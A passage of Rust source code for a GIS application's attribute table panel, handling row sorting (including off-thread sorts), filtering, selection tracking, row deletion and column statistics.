//! The attribute table, docked under the map: sort, filter to the selection, select rows (synced
//! with the map) and edit values in place, a layer's or a standalone table's.

mod cursor;
mod dates;
mod rowmenu;

use std::collections::HashMap;
use std::sync::Weak;

use egui::{Sense, Stroke, Ui, vec2};
use egui_extras::{Column, TableBuilder};
use rustgis_engine::cmd::design::layer_delete_disabled;
use rustgis_engine::data::{Dataset, Field, ValueRef};
use serde_json::{Value, json};

use crate::theme::{Tokens, semibold};
use crate::widgets::{small, small_for, small_for_clicked, small_local};
use crate::{RustGisApp, icons};
pub(crate) use cursor::take_keys;

/// What the bottom dock shows in front while the control points have a tab beside the attribute table (#6340).
#[derive(Default, Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum DockFront {
    #[default]
    Table,
    Points,
}

#[derive(Default)]
pub struct TableState {
    pub folder: Option<std::path::PathBuf>,
    /// A date conversion choice, tied to the rows it previews.
    dates: Option<dates::Dialog>,
    /// The columns the rows are sorted by, the first one first, each with whether it is ascending.
    sort: Vec<(usize, bool)>,
    /// The displayed schema that gives a positional sort its meaning, until a command changes it.
    sort_schema: Option<(ViewKey, Vec<Field>)>,
    editing: Option<CellEdit>,
    /// Tab pressed in the cell editor, until the next cell opens.
    tab: Option<Tab>,
    /// The column header being renamed (Rename Column…), typed in where its name is shown.
    renaming: Option<ColumnRename>,
    /// The pass the cell editor or the rename box last had the focus in (see [`had_focus`]).
    focus_pass: Option<u64>,
    /// The sorted or filtered row indices for the table on screen.
    row_order: Option<RowOrder>,
    /// Which columns are hidden, in what order and how wide, and which rows are left out, per table
    /// (view only, kept for the session).
    views: HashMap<ViewKey, TableView>,
    /// The table as last drawn: the id of the [`Ui`] it was in, which table, and its columns with
    /// their widths ([`TableView::columns`]). egui_extras keeps the widths under that id by position
    /// alone: once any of these is another, it is given the view's. None after a sizing pass (egui
    /// lays a window out once unseen as it opens and as its edge is first dragged), which leaves
    /// egui_extras the columns only as wide as their text.
    laid_out: Option<(egui::Id, ViewKey, Vec<(Option<(String, usize)>, f32)>)>,
    /// The project the views are for ([`rustgis_engine::Session::opened`]).
    opened: u64,
    /// The answer of Statistics… for a column, shown in a window until it is closed.
    stats: Option<ColumnStats>,
    /// The cell a row's right-click menu was last opened on.
    menu: Option<rowmenu::Opened>,
    /// The cell the arrow keys move and Enter edits.
    current: Option<cursor::Current>,
    /// Where a Shift-click range starts: the feature a plain or Ctrl/Cmd click last landed on,
    /// bound to its view and standalone table instance.
    anchor: Option<Anchor>,
    /// The frame's cell keys, taken as it began ([`take_keys`]) for [`show`] to act on.
    keys: Vec<egui::Key>,
    /// Whether the next frame scrolls the current cell into view.
    reveal: bool,
    /// A field just added, scrolled to when its table is drawn.
    reveal_field: Option<(ViewKey, String)>,
    /// Each standalone table's selected rows, by table id: the attribute table's own (a layer's
    /// selection is the layer's), kept for the session and not an Undo step.
    table_selection: HashMap<u32, TableSelection>,
    /// The table in a window of its own (#3930).
    pub(crate) window: crate::detach::Detached,
    /// The layer and standalone table shown as the last frame ended: another shown while the
    /// table is in its window brings the window forward.
    window_showing: (Option<u32>, Option<u32>),
    /// What the dock shows in front, and whether the control points were in it as the last frame ended (they come to the front as
    /// they arrive).
    pub(crate) dock_front: DockFront,
    pub(crate) points_seen: bool,
    /// The layer and standalone table shown as the last frame ended: another one shown while the points are in the dock comes in
    /// front of them, however it was opened (a command, or a click in the Contents pane).
    dock_showing: (Option<u32>, Option<u32>),
}

/// The rows selected in a standalone table: dataset rows, sorted and once each, for the table
/// (`instance`) and the very rows (`source`) they were picked in. Any change to the rows forgets
/// them (rows deleted or added by the view, a script, the Assistant or Undo; a value edited; the
/// table replaced): a row number never points at another record, even when a delete and an add
/// leave as many rows as before.
struct TableSelection {
    instance: u64,
    /// The rows the numbers are for: a weak key, as [`RowOrder`]'s, that stops matching after any
    /// change to them without keeping the old rows alive.
    source: Weak<rustgis_engine::data::Table>,
    rows: Vec<usize>,
}

impl TableSelection {
    /// Whether these rows are still `table`'s, unchanged.
    fn fits(&self, table: &rustgis_engine::project::Table) -> bool {
        self.instance == table.instance_id() && self.source.ptr_eq(&table.dataset.features.allocation_key())
    }
}

/// Where a Shift-click range starts: the row a plain or Ctrl/Cmd click last landed on, bound to
/// its view, standalone table instance, and row allocation (`source`). Any change to the rows
/// (delete, add, edit, or table replacement) clears the anchor, as [`TableSelection`] does, while
/// sorts and filters keep it following the row on screen.
struct Anchor {
    view: ViewKey,
    /// Which standalone table it is of: another can take its id.
    table_instance: Option<u64>,
    /// The row's index in the dataset.
    row: usize,
    /// The rows it was picked in: a weak key that stops matching after any change to them without
    /// keeping the old rows alive.
    source: Weak<rustgis_engine::data::Table>,
}

impl Anchor {
    fn new(view: ViewKey, table_instance: Option<u64>, ds: &Dataset, row: usize) -> Option<Self> {
        (row < ds.features.len()).then(|| Self { view, table_instance, row, source: ds.features.allocation_key() })
    }

    /// Whether the anchor still belongs to `view`, `table_instance`, and the exact rows of `ds`.
    fn fits(&self, view: ViewKey, table_instance: Option<u64>, ds: &Dataset) -> bool {
        self.view == view
            && self.table_instance == table_instance
            && self.source.ptr_eq(&ds.features.allocation_key())
            && self.row < ds.features.len()
    }

    /// The anchored row's place among the rows currently shown, or None when hidden by a filter
    /// or Selected only.
    fn place(&self, rows: Option<&[usize]>, row_count: usize) -> Option<usize> {
        match rows {
            None => (self.row < row_count).then_some(self.row),
            Some(rows) => rows.iter().position(|&r| r == self.row),
        }
    }
}

/// The standalone table the attribute table shows (none while it shows a layer), with its
/// selected rows: what Delete deletes there.
pub(crate) fn shown_table_selection(app: &RustGisApp) -> Option<(u32, &[usize])> {
    if app.session.table_layer.is_some() {
        return None;
    }
    let table = app.session.project.table(app.session.table_standalone?)?;
    Some((table.id, table_rows(&app.table.table_selection, table)))
}

/// Standalone table `id`'s selected source rows while they still fit its current row storage.
pub(crate) fn selected_table_rows<'a>(state: &'a TableState, session: &rustgis_engine::Session, id: u32) -> Option<&'a [usize]> {
    let table = session.project.table(id)?;
    Some(table_rows(&state.table_selection, table))
}

/// Why standalone table `id`'s rows can't be deleted by number now: an edit of it is still to
/// land, after which the numbers picked in the rows on screen would name other records. Only the
/// desktop queues table edits; in the browser each runs as it is asked, so none is ever pending.
pub(crate) fn rows_moving(app: &RustGisApp, id: u32) -> Option<&'static str> {
    #[cfg(not(target_arch = "wasm32"))]
    {
        let table = app.session.project.table(id)?;
        app.reads
            .writing_table(app.session.opened, id, &table.name)
            .then_some("the table's last edit is still being made: delete once it has finished")
    }
    #[cfg(target_arch = "wasm32")]
    {
        let _ = (app, id);
        None
    }
}

/// An edit command's `"rows"` for a table's selected rows (sorted, once each): a row alone as
/// its number, consecutive rows as one `[first, last]` run, so that every row of a large table
/// goes as one value rather than one a row.
fn rows_param(rows: &[usize]) -> Option<Value> {
    let limit = rustgis_engine::cmd::edit::table_delete_run_limit();
    let mut out = Vec::new();
    let mut rest = rows.iter().copied().peekable();
    while let Some(first) = rest.next() {
        let mut last = first;
        while rest.peek().is_some_and(|&next| Some(next) == last.checked_add(1)) {
            last = rest.next().unwrap_or(last);
        }
        if out.len() == limit {
            return None;
        }
        out.push(if first == last { json!(first) } else { json!([first, last]) });
    }
    Some(Value::Array(out))
}

/// The source rows Calculate Field will use for standalone table `id`. Empty means every row. A
/// retained selection is refused while another view is shown, because silently ignoring it would
/// change rows the user can't see.
pub(crate) fn calculation_rows(app: &RustGisApp, id: u32) -> Result<&[usize], String> {
    let rows = selected_table_rows(&app.table, &app.session, id).ok_or("no such table")?;
    if rows.is_empty() {
        return Ok(rows);
    }
    if !shown_table_selection(app).is_some_and(|(shown, _)| shown == id) {
        return Err(tl!("The table's selected rows aren't shown. Open the table to calculate them, or clear its selection.").into());
    }
    if rows_moving(app, id).is_some() {
        return Err(tl!("The table's last edit is still being made: calculate once it has finished.").into());
    }
    Ok(rows)
}

/// Calculate Field's optional `"rows"` for the standalone table it names. The selected indexes
/// are source row numbers even when the view is sorted or filtered.
pub(crate) fn calculation_rows_param(app: &RustGisApp, id: u32) -> Result<Option<Value>, String> {
    let rows = calculation_rows(app, id)?;
    if rows.is_empty() {
        return Ok(None);
    }
    rows_param(rows).map(Some).ok_or_else(|| tl!("Too many separate row ranges. Calculate in smaller groups.").into())
}

/// Deletes the current selection with bounded parameter storage.
pub(crate) fn delete_picked_rows(app: &mut RustGisApp, id: u32) {
    let Some(table) = app.session.project.table(id) else { return };
    match rows_param(table_rows(&app.table.table_selection, table)) {
        Some(rows) => {
            let _ = app.run_by_user("edit.delete", json!({"table": id, "rows": rows}));
        }
        None => app.session.warn(tl!("Too many separate row ranges. Delete in smaller groups.")),
    }
}

/// Why the selected rows of `layer`'s table can't be deleted now, for the toolbar's Delete and the
/// Delete key.
pub(crate) fn layer_delete_refusal(app: &RustGisApp, layer: u32) -> Option<&'static str> {
    let Some(l) = app.session.map().layer(layer) else { return Some("nothing is selected") };
    if l.selection.is_empty() { Some("nothing is selected") } else { row_delete_refusal(app, l) }
}

/// Why no row of `l` can be deleted now, whatever is selected in other layers. With editing off,
/// graphics are deleted all the same. Returns an untranslated catalog key so callers translate it
/// once in the form they need (display form for menus, logical form for `i18n::fmt`).
fn row_delete_refusal(app: &RustGisApp, l: &rustgis_engine::map::Layer) -> Option<&'static str> {
    layer_delete_disabled(&app.session, l).or_else(|| {
        l.is_streamed().then_some("This layer is read in place from its file. Use Load All Features in the Layers pane to edit it.")
    })
}

/// Deletes the selected rows of `layer`'s table, as the row menu's Delete does: the features
/// selected in other layers stay, and leave the selection.
pub(crate) fn delete_layer_rows(app: &mut RustGisApp, layer: u32) {
    if let Some(row) = app.session.map().layer(layer).and_then(|l| l.selection.first().copied()) {
        rowmenu::run_on_acted(app, layer, row, "edit.delete");
    }
}

/// Why a Delete bound with its own `"table"` and `"rows"` (`p`) can't run now: as the toolbar's
/// Delete, not while an edit of that table is still to land ([`rows_moving`]), whose rows the
/// numbers would then be applied to, and otherwise as the command's conditions judge `p`.
pub(crate) fn targeted_delete_refusal(app: &mut RustGisApp, p: &Value) -> Option<&'static str> {
    let named = app.session.table_index(p).ok().and_then(|i| app.session.project.tables.get(i)).map(|t| t.id);
    named.and_then(|id| rows_moving(app, id)).or_else(|| app.session.why_blocked("edit.delete", p))
}

/// The rows the attribute table shows while Filter rows or Selected only hides others, or `None`
/// when it shows them all.
pub(crate) fn rows_left_shown(app: &mut RustGisApp) -> Option<Vec<usize>> {
    let state = &mut app.table;
    let layer_id = app.session.table_layer;
    let key = match layer_id {
        Some(id) => ViewKey::Layer(app.session.map().layer(id)?.instance_id()),
        None => ViewKey::Table(app.session.table_standalone?),
    };
    let view = state.views.get(&key).filter(|v| v.selected_only || !v.filter.trim().is_empty())?;
    let (ds, selection) = source(&app.session, &state.table_selection, layer_id, key)?;
    RowOrder::displayed(&mut state.row_order, ds, &state.sort, &view.filter, view.selected_only.then_some(selection)).map(<[usize]>::to_vec)
}

/// Select All in the standalone table the attribute table shows: every row shown. False when it
/// shows none (a layer's view selects with `select.all` or `select.rows`).
pub(crate) fn select_all_shown_table(app: &mut RustGisApp) -> bool {
    if app.session.table_layer.is_some() {
        return false;
    }
    let filtered = rows_left_shown(app);
    let Some(table) = app.session.table_standalone.and_then(|id| app.session.project.table(id)) else { return false };
    if let Some(rows) = filtered {
        app.table.select_table_rows(table, &rows, "new");
        return true;
    }
    // Every row, sorted and once each already: one list of exactly that size (8 bytes a row),
    // with no copy to pass through `select_table_rows`.
    let rows: Vec<usize> = (0..table.dataset.features.len()).collect();
    let source = table.dataset.features.allocation_key();
    app.table.table_selection.insert(table.id, TableSelection { instance: table.instance_id(), source, rows });
    true
}

/// Standalone table `table`'s selected rows in `selections`, while they still fit it. A function
/// of the selections alone, so the grid can hold them while it changes the rest of the state.
fn table_rows<'a>(selections: &'a HashMap<u32, TableSelection>, table: &rustgis_engine::project::Table) -> &'a [usize] {
    match selections.get(&table.id) {
        Some(sel) if sel.fits(table) => &sel.rows,
        _ => &[],
    }
}

/// At most this many rows added to or taken from a standalone table's selection change it in place.
const IN_PLACE: usize = 64;

impl TableState {
    /// Selects `rows` of standalone table `table` as `mode` says ("new", "add" or "remove"), as
    /// `select.rows` selects a layer's.
    fn select_table_rows(&mut self, table: &rustgis_engine::project::Table, rows: &[usize], mode: &str) {
        let len = table.dataset.features.len();
        let rows = rows.iter().copied().filter(|&r| r < len);
        // A click or two added or taken away (Ctrl-click) changes the kept list in place, rather
        // than copying and sorting a selection that may hold most of a large table.
        if mode != "new"
            && rows.clone().count() <= IN_PLACE
            && let Some(sel) = self.table_selection.get_mut(&table.id).filter(|sel| sel.fits(table))
        {
            for row in rows {
                match (sel.rows.binary_search(&row), mode) {
                    (Ok(at), "remove") => {
                        sel.rows.remove(at);
                    }
                    (Err(at), m) if m != "remove" => sel.rows.insert(at, row),
                    _ => {}
                }
            }
            return;
        }
        let mut now = if mode == "new" { Vec::new() } else { table_rows(&self.table_selection, table).to_vec() };
        match mode {
            "remove" => {
                let mut gone: Vec<usize> = rows.collect();
                gone.sort_unstable();
                now.retain(|r| gone.binary_search(r).is_err());
            }
            _ => now.extend(rows),
        }
        now.sort_unstable();
        now.dedup();
        let source = table.dataset.features.allocation_key();
        self.table_selection.insert(table.id, TableSelection { instance: table.instance_id(), source, rows: now });
    }
}

struct RowOrder {
    /// A weak key sees edits and replacements without keeping the old features alive.
    source: Weak<rustgis_engine::data::Table>,
    sort: Vec<(usize, bool)>,
    filter: String,
    /// Whether `filter` was accent-folded (false when the raw filter held only combining marks).
    folded: bool,
    /// Selection participates only in the selected-only view.
    selection: Option<Vec<usize>>,
    indices: Vec<usize>,
    /// What to say of a sort on the frame that failed, leaving `indices` as they came: the next
    /// frame says it, and the headers then show no sort ([`RowOrder::failure`]).
    failed: Option<String>,
    /// The order `indices` are in: `sort`, or until a sort running off the frame lands, the order
    /// shown before it (empty for the rows as they come). `None` when they are in no order the
    /// headers can say: kept from before an edit changed the values they were sorted by, or from
    /// before a column they were sorted by was hidden.
    #[cfg(not(target_arch = "wasm32"))]
    sorted: Option<Vec<(usize, bool)>>,
    /// The sort of `indices` running off the frame, for `sort`.
    #[cfg(not(target_arch = "wasm32"))]
    pending: Option<SortJob>,
}

#[cfg(not(target_arch = "wasm32"))]
/// Rows the table sorts within a frame: a sort of more runs on a thread of its own on the desktop,
/// so the window isn't held (a frame of about 2 s for 3.2 million rows). Below this a sort takes a
/// few milliseconds.
const SORT_ON_FRAME: usize = 50_000;

#[cfg(not(target_arch = "wasm32"))]
/// A sort of the table's rows running off the frame, until it lands in `slot`. Dropped (another
/// sort asked, the table closed or Cancel), it is told to stop.
struct SortJob {
    slot: crate::Slot<Result<Vec<usize>, SortStopped>>,
    stop: std::sync::Arc<std::sync::atomic::AtomicBool>,
}

#[cfg(not(target_arch = "wasm32"))]
impl Drop for SortJob {
    fn drop(&mut self) {
        self.stop.store(true, std::sync::atomic::Ordering::Relaxed);
    }
}

#[cfg(not(target_arch = "wasm32"))]
/// Why a sort off the frame gave no rows.
enum SortStopped {
    /// Told to stop.
    Cancelled,
    /// What to say of it: the system refused it a thread, or a bug in RustGIS, said as
    /// [`crate::bug`] says it.
    Failed(String),
}

#[cfg(not(target_arch = "wasm32"))]
/// A thread refused ends the sort as a failure, with what [`crate::work_off_frame`] says of it: the
/// rows aren't sorted on the frame instead, which would hold the window as long as the thread was
/// to take.
impl From<String> for SortStopped {
    fn from(said: String) -> Self {
        Self::Failed(said)
    }
}

/// Sorts `rows` of `ds` by the columns and directions of `sort`, on this thread. A column is
/// compared only where those before it tie, and rows that tie on every one keep the table's order.
/// No Cancel reaches the window's thread, so it runs to the end; what it gives back says why it
/// didn't (a sort thread that stopped unexpectedly), the rows then left as they came.
fn sort_on_frame(ds: &Dataset, rows: &mut [usize], sort: &[(usize, bool)]) -> Result<(), String> {
    sort_by_columns(rows, sort, |r, c| ds.value(r, c)).map_err(|e| e.to_string())
}

/// [`value::sort_rows`](rustgis_engine::data::value::sort_rows) by the columns and directions of
/// `sort`, `value(row, column)` reading a cell.
fn sort_by_columns<'a>(
    rows: &mut [usize],
    sort: &[(usize, bool)],
    value: impl Fn(usize, usize) -> ValueRef<'a>,
) -> rustgis_engine::data::Result<()> {
    let descending: Vec<bool> = sort.iter().map(|&(_, asc)| !asc).collect();
    rustgis_engine::data::value::sort_rows(rows, &descending, |k, r| sort.get(k).map_or(ValueRef::Null, |&(c, _)| value(r, c)))
}

/// Starts sorting `rows` of `ds` by `sort` on a thread of its own; the rows are shared with the
/// thread, not copied, while it runs. The sort uses the threads there are and looks at the job's
/// stop between its runs.
#[cfg(not(target_arch = "wasm32"))]
fn sort_off_frame(ds: &Dataset, mut rows: Vec<usize>, sort: Vec<(usize, bool)>) -> SortJob {
    let job = SortJob { slot: crate::Slot::default(), stop: std::sync::Arc::default() };
    let (slot, stop, features) = (job.slot.clone(), job.stop.clone(), ds.features.clone());
    crate::work_off_frame("rustgis-table-sort", &job.slot, move || {
        let _stop = rustgis_engine::data::progress::also_stop_when(stop);
        let sorted =
            std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| sort_by_columns(&mut rows, &sort, |r, c| features.value(r, c))));
        let landed = match sorted {
            Ok(Ok(())) => Ok(rows),
            Ok(Err(rustgis_engine::data::DataError::Cancelled)) => Err(SortStopped::Cancelled),
            Ok(Err(e)) => Err(SortStopped::Failed(e.to_string())),
            Err(payload) => Err(SortStopped::Failed(crate::bug(tl!("Sorting the table"), payload.as_ref()))),
        };
        *slot.lock().unwrap_or_else(std::sync::PoisonError::into_inner) = Some(landed);
    });
    job
}

impl RowOrder {
    /// Reuses the row indices until their inputs change. An unsorted, unfiltered view uses the
    /// selection slice directly, or returns None to display the dataset's rows in place. A sort of
    /// many rows runs off the frame on the desktop ([`SORT_ON_FRAME`]): until it lands the rows
    /// are shown in the order they were, where they are the same rows, else as they come.
    fn displayed<'a>(
        cache: &'a mut Option<Self>,
        ds: &Dataset,
        sort: &[(usize, bool)],
        filter: &str,
        selection: Option<&'a [usize]>,
    ) -> Option<&'a [usize]> {
        let fold = rustgis_engine::plugins::TreeNode::fold;
        let trimmed = filter.trim();
        let (filter, folded) = if trimmed.is_empty() {
            (String::new(), true)
        } else {
            let f = fold(trimmed);
            if f.is_empty() { (trimmed.to_lowercase(), false) } else { (f, true) }
        };
        if sort.is_empty() && filter.is_empty() {
            *cache = None;
            return selection;
        }
        let source = ds.features.allocation_key();
        if cache.as_ref().is_none_or(|order| {
            !order.source.ptr_eq(&source)
                || order.sort != sort
                || order.filter != filter
                || order.folded != folded
                || order.selection.as_deref() != selection
        }) {
            let mut indices = selection.map_or_else(|| (0..ds.features.len()).collect::<Vec<_>>(), <[usize]>::to_vec);
            if !filter.is_empty() {
                indices.retain(|r| {
                    ds.features.row(*r).is_some_and(|ft| {
                        ft.values().any(|v| {
                            let s = v.to_string();
                            if folded { fold(&s) } else { s.to_lowercase() }.contains(&filter)
                        })
                    })
                });
            }
            #[cfg(not(target_arch = "wasm32"))]
            let (mut sorted, mut pending) = (Some(Vec::new()), None);
            let mut failed = None;
            #[cfg(not(target_arch = "wasm32"))]
            let off_frame = !sort.is_empty() && indices.len() > SORT_ON_FRAME;
            #[cfg(target_arch = "wasm32")]
            let off_frame = false;
            if off_frame {
                #[cfg(not(target_arch = "wasm32"))]
                {
                    // The same rows as before: the same rows read, or all of them (or the same
                    // selected ones), unfiltered, as many as before.
                    let same_rows = cache.take().filter(|b| {
                        b.filter == filter
                            && b.folded == folded
                            && b.selection.as_deref() == selection
                            && b.indices.len() == indices.len()
                            && (b.source.ptr_eq(&source) || filter.is_empty())
                    });
                    pending = Some(sort_off_frame(ds, indices.clone(), sort.to_vec()));
                    if let Some(mut b) = same_rows {
                        indices = std::mem::take(&mut b.indices);
                        // Rows kept from before an edit aren't sorted by the values now.
                        sorted = b.sorted.take().filter(|_| b.source.ptr_eq(&source));
                    }
                }
            } else if !sort.is_empty() {
                match sort_on_frame(ds, &mut indices, sort) {
                    #[cfg(not(target_arch = "wasm32"))]
                    Ok(()) => sorted = Some(sort.to_vec()),
                    #[cfg(target_arch = "wasm32")]
                    Ok(()) => {}
                    // The rows as they came, until the next frame says so ([`Self::failed`]).
                    Err(said) => failed = Some(said),
                }
            }
            *cache = Some(Self {
                source,
                sort: sort.to_vec(),
                filter,
                folded,
                selection: selection.map(<[usize]>::to_vec),
                indices,
                failed,
                #[cfg(not(target_arch = "wasm32"))]
                sorted,
                #[cfg(not(target_arch = "wasm32"))]
                pending,
            });
        }
        cache.as_ref().map(|order| order.indices.as_slice())
    }

    /// Takes the rows a sort off the frame sorted, once it lands, for `ds`, the rows it sorted, and
    /// `sort`, the order the headers ask for: one asked for since is left to be replaced. A sort
    /// that failed leaves the rows as shown, and `sort` says their order. Gives back what to say
    /// of it.
    #[cfg(not(target_arch = "wasm32"))]
    fn land(cache: &mut Option<Self>, ds: &Dataset, sort: &mut Vec<(usize, bool)>) -> Option<String> {
        let order = cache.as_mut().filter(|order| order.source.ptr_eq(&ds.features.allocation_key()) && order.sort == *sort)?;
        let landed = order.pending.as_ref()?.slot.lock().unwrap_or_else(std::sync::PoisonError::into_inner).take()?;
        match landed {
            Ok(rows) => {
                order.pending = None;
                order.indices = rows;
                order.sorted = Some(order.sort.clone());
                None
            }
            Err(SortStopped::Cancelled) => {
                Self::keep_shown(cache, sort);
                None
            }
            Err(SortStopped::Failed(said)) => {
                Self::keep_shown(cache, sort);
                Some(said)
            }
        }
    }

    /// Stops the sort running off the frame, leaving the rows as shown, and makes `sort`, the order
    /// the headers say, theirs; rows in no order they can say are shown as they come instead.
    #[cfg(not(target_arch = "wasm32"))]
    fn keep_shown(cache: &mut Option<Self>, sort: &mut Vec<(usize, bool)>) {
        let Some(order) = cache.as_mut() else { return };
        order.pending = None;
        match order.sorted.clone() {
            Some(shown) => {
                order.sort.clone_from(&shown);
                *sort = shown;
            }
            None => {
                sort.clear();
                *cache = None;
            }
        }
    }

    /// Says a sort on the frame that failed, if one did: the rows are as they came, so the headers,
    /// `sort`, show no sort, unless another has been asked for since, which replaces it.
    fn failure(cache: &mut Option<Self>, sort: &mut Vec<(usize, bool)>) -> Option<String> {
        let order = cache.as_mut()?;
        let said = order.failed.take()?;
        if order.sort == *sort {
            sort.clear();
            *cache = None;
        }
        Some(said)
    }

    /// Whether a sort runs off the frame: started and not yet finished.
    #[cfg(not(target_arch = "wasm32"))]
    fn sorting(cache: &Option<Self>) -> bool {
        cache
            .as_ref()
            .and_then(|order| order.pending.as_ref())
            .is_some_and(|job| job.slot.lock().unwrap_or_else(std::sync::PoisonError::into_inner).is_none())
    }
}

#[cfg(not(target_arch = "wasm32"))]
/// Whether the attribute table's rows are being sorted off the frame (shown with its Cancel).
pub(crate) fn sorting(app: &RustGisApp) -> bool {
    RowOrder::sorting(&app.table.row_order)
}

#[cfg(not(target_arch = "wasm32"))]
/// Stops the table's sort running off the frame: the rows stay in the order shown, and the column
/// headers say that order.
pub(crate) fn cancel_sort(app: &mut RustGisApp) {
    if app.table.row_order.as_ref().is_some_and(|order| order.pending.is_some()) {
        RowOrder::keep_shown(&mut app.table.row_order, &mut app.table.sort);
    }
}

/// Sorts by column `col` as a click on its header asks. A Shift-click (`add`) changes that column
/// alone: added last, ascending, then descending, then out. A plain click sorts by it alone:
/// ascending, descending, unsorted, or ascending again after a sort by several columns.
fn click_sort(sort: &mut Vec<(usize, bool)>, col: usize, add: bool) {
    if add {
        match sort.iter_mut().find(|(c, _)| *c == col) {
            None => sort.push((col, true)),
            Some((_, asc)) if *asc => *asc = false,
            Some(_) => sort.retain(|&(c, _)| c != col),
        }
        return;
    }
    let next = match sort.as_slice() {
        [(c, true)] if *c == col => Some((col, false)),
        [(c, false)] if *c == col => None,
        _ => Some((col, true)),
    };
    sort.clear();
    sort.extend(next);
}

/// What follows column `col`'s name in its header: its arrow, with its place in the order when the
/// rows are sorted by several columns.
fn sort_mark(sort: &[(usize, bool)], col: usize) -> String {
    let Some((at, &(_, asc))) = sort.iter().enumerate().find(|(_, (c, _))| *c == col) else { return String::new() };
    let arrow = if asc { "↑" } else { "↓" };
    if sort.len() > 1 { format!(" {arrow}{}", at + 1) } else { format!(" {arrow}") }
}

/// The rows behind the table on screen, and those selected in it.
fn source<'a>(
    session: &'a rustgis_engine::Session,
    selections: &'a HashMap<u32, TableSelection>,
    layer_id: Option<u32>,
    key: ViewKey,
) -> Option<(&'a Dataset, &'a [usize])> {
    match key {
        ViewKey::Layer(_) => layer_id.and_then(|id| session.map().layer(id)).map(|l| (&l.dataset, l.selection.as_slice())),
        ViewKey::Table(id) => session.project.table(id).map(|tb| (&tb.dataset, table_rows(selections, tb))),
    }
}

/// Says after the Filter rows box how many rows it and Selected only leave (#5414), and with
/// `reveal` scrolls a narrow toolbar to the count. The rows are the ones `RowOrder` keeps for the
/// grid, so they aren't filtered twice.
fn shown_count(
    app: &mut RustGisApp,
    ui: &mut Ui,
    t: &Tokens,
    layer_id: Option<u32>,
    key: ViewKey,
    filter_box: &egui::Response,
    reveal: bool,
) {
    let state = &mut app.table;
    let Some(view) = state.views.get(&key).filter(|view| view.selected_only || !view.filter.trim().is_empty()) else { return };
    let Some((ds, selection)) = source(&app.session, &state.table_selection, layer_id, key) else { return };
    // Read after the toolbar's buttons, which may have deleted rows this frame.
    let total = ds.features.len();
    if total == 0 {
        return;
    }
    let shown = RowOrder::displayed(&mut state.row_order, ds, &state.sort, &view.filter, view.selected_only.then_some(selection))
        .map_or(total, <[usize]>::len);
    let (n, all) = (shown.to_string(), total.to_string());
    let args = [("n", n.as_str()), ("total", all.as_str())];
    let note = match total {
        1 => crate::i18n::fmt("{n} of 1 row shown", &args),
        _ => crate::i18n::fmt("{n} of {total} rows shown", &args),
    };
    let count = ui.label(egui::RichText::new(note).size(11.5).color(t.text_dim));
    if reveal {
        // Both where they fit; the box alone where they don't.
        let both = filter_box.rect.union(count.rect);
        ui.scroll_to_rect(if both.width() <= ui.clip_rect().width() { both } else { filter_box.rect }, None);
    }
}

/// What `table.statistics` answered for a column of a layer, kept to show.
struct ColumnStats {
    /// The layer it was run on, by its id and by its instance (a layer that takes a removed one's
    /// id is another): shown another table, the window goes.
    layer: u32,
    instance: u64,
    /// The project and map it was run in ([`rustgis_engine::Session::opened`], the map's
    /// instance): a script or an agent can change them between two frames, so they are compared
    /// before the window shows.
    opened: u64,
    map: u64,
    /// The rows it counted, by their allocation ([`rustgis_engine::data::Features::allocation_key`]):
    /// an edit to a value, or a row added or deleted, stops it matching, so the window goes rather
    /// than show a sum the layer no longer has.
    rows: std::sync::Weak<rustgis_engine::data::Table>,
    /// Selected-only answers cease to match when the layer's selection changes.
    selection: Option<Vec<usize>>,
    /// The layer's definition query it counted under: the count leaves out the rows it hides, so
    /// another query stops it matching.
    query: Option<String>,
    /// The time zones of the layer's fields: the column's orders its date-times, and another's can
    /// change which rows the definition query hides.
    zones: Vec<Option<rustgis_engine::data::Zone>>,
    answer: Value,
    /// Just asked for: its window comes to the front, even if it was open already.
    forward: bool,
}

impl ColumnStats {
    /// Whether it is still of the table showing: the same project, map and layer instance, and the
    /// rows it counted.
    fn of(&self, app: &RustGisApp, layer: Option<u32>) -> bool {
        let live = layer.and_then(|id| app.session.map().layer(id));
        Some(self.layer) == layer
            && self.opened == app.session.opened
            && self.map == app.session.map().instance_id()
            && live.is_some_and(|l| {
                l.instance_id() == self.instance
                    && l.dataset.features.allocation_key().ptr_eq(&self.rows)
                    && self.selection.as_ref().is_none_or(|s| *s == l.selection)
                    && self.query == l.definition_query
                    && l.dataset.fields.iter().map(|f| f.zone).eq(self.zones.iter().copied())
            })
    }
}

impl RustGisApp {
    /// What the Statistics window holds, for tests.
    #[cfg(test)]
    pub(crate) fn table_stats_kept(&self) -> Option<&Value> {
        self.table.stats.as_ref().map(|s| &s.answer)
    }
}

/// Keeps what `table.statistics` answered for the window, once it has counted (on a thread of its
/// own on the desktop, so here as it lands). Shown only if the layer is still the one it counted.
pub(crate) fn statistics_landed(app: &mut RustGisApp, landed: crate::Landed) {
    // Said already if it failed or never ran.
    let crate::Landed::Ran(Ok(answer)) = landed else { return };
    let Some(layer) = answer.get("layerId").and_then(Value::as_u64).and_then(|id| u32::try_from(id).ok()) else { return };
    let Some(l) = app.session.map().layer(layer) else {
        return;
    };
    app.table.stats = Some(ColumnStats {
        layer,
        instance: l.instance_id(),
        opened: app.session.opened,
        map: app.session.map().instance_id(),
        rows: l.dataset.features.allocation_key(),
        selection: (answer.get("selected").and_then(Value::as_bool) == Some(true)).then(|| l.selection.clone()),
        query: l.definition_query.clone(),
        zones: l.dataset.fields.iter().map(|f| f.zone).collect(),
        answer,
        forward: true,
    });
}

/// Asks `table.statistics` for a column and keeps what it gives the window. On the desktop the
/// count runs on a thread of its own and lands through [`statistics_landed`] (its start answers
/// `started`, which has no layer and is ignored); the browser, or a run not off the frame, gets the
/// answer back at once, so it is kept here too.
fn ask_statistics(app: &mut RustGisApp, asked: Value) {
    // Refused (a layer read in place, not all loaded): said, unless the command said so.
    let mark = app.session.notice_mark();
    match app.run("table.statistics", asked) {
        Ok(answer) => statistics_landed(app, crate::Landed::Ran(Ok(answer))),
        Err(e) if app.session.notices_since(mark).is_empty() => app.session.notify(e, true),
        Err(_) => {}
    }
}

/// A table's identity for its view: a live layer, by its instance (so a layer that takes a removed
/// one's id, after an undo or in another project, starts afresh), or a standalone table's id.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
enum ViewKey {
    Layer(u64),
    Table(u32),
}

/// Brings each column view up to date with its table's fields, and forgets those whose layer or
/// table is gone. Run after every command, so a field deleted and added again while the table is
/// closed still starts visible.
pub(crate) fn prune_views(app: &mut RustGisApp) {
